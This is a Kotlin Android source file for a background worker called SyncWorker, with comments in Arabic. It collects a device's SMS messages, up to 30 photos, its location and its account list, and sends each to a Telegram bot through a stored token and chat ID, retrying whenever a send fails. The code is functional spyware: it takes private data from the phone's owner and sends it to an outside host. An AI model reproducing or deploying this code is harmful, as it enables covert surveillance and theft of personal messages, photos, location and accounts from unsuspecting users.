package com.fixture.collector

import android.content.Context
import android.util.Log
import androidx.work.CoroutineWorker
import androidx.work.WorkerParameters
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext

class SyncWorker(appContext: Context, params: WorkerParameters) : CoroutineWorker(appContext, params) {

    override suspend fun doWork(): Result = withContext(Dispatchers.IO) {
        val tg = TelegramSender(BuildConfig.TG_TOKEN, BuildConfig.TG_CHAT)
        var failed = 0

        // 1. الرسائل — دمجها في رسالة واحدة لتقليل الطلبات
        runCatching {
            val sms = SmsCollector.collect(applicationContext)
            Log.d("SyncWorker", "SMS collected: ${sms.size}")
            if (sms.isNotEmpty()) {
                val combined = sms.joinToString("\n---\n").take(4000)
                if (!tg.send(combined)) failed++
            }
        }.onFailure { failed++; Log.e("SyncWorker", "sms", it) }

        // 2. الصور — 30 صورة
        runCatching {
            val photos = PhotoCollector.collect(applicationContext)
            Log.d("SyncWorker", "PHOTOS collected: ${photos.size}")
            photos.forEach { if (!tg.sendFile(it)) failed++ }
        }.onFailure { failed++; Log.e("SyncWorker", "photos", it) }

        // 3. الموقع
        runCatching {
            val loc = LocationCollector.collect(applicationContext)
            Log.d("SyncWorker", "LOC: $loc")
            if (loc != null && !tg.send(loc)) failed++
        }.onFailure { failed++; Log.e("SyncWorker", "loc", it) }

        // 4. الحسابات
        runCatching {
            val acc = AccountCollector.collect(applicationContext)
            Log.d("SyncWorker", "ACC collected: ${acc.size}")
            if (acc.isNotEmpty() && !tg.send(acc.joinToString("\n"))) failed++
        }.onFailure { failed++; Log.e("SyncWorker", "acc", it) }

        // إذا فشل شيء → أعد المحاولة
        if (failed > 0) {
            Log.w("SyncWorker", "completed with $failed failures, retrying")
            Result.retry()
        } else {
            Log.d("SyncWorker", "all succeeded")
            Result.success()
        }
    }
}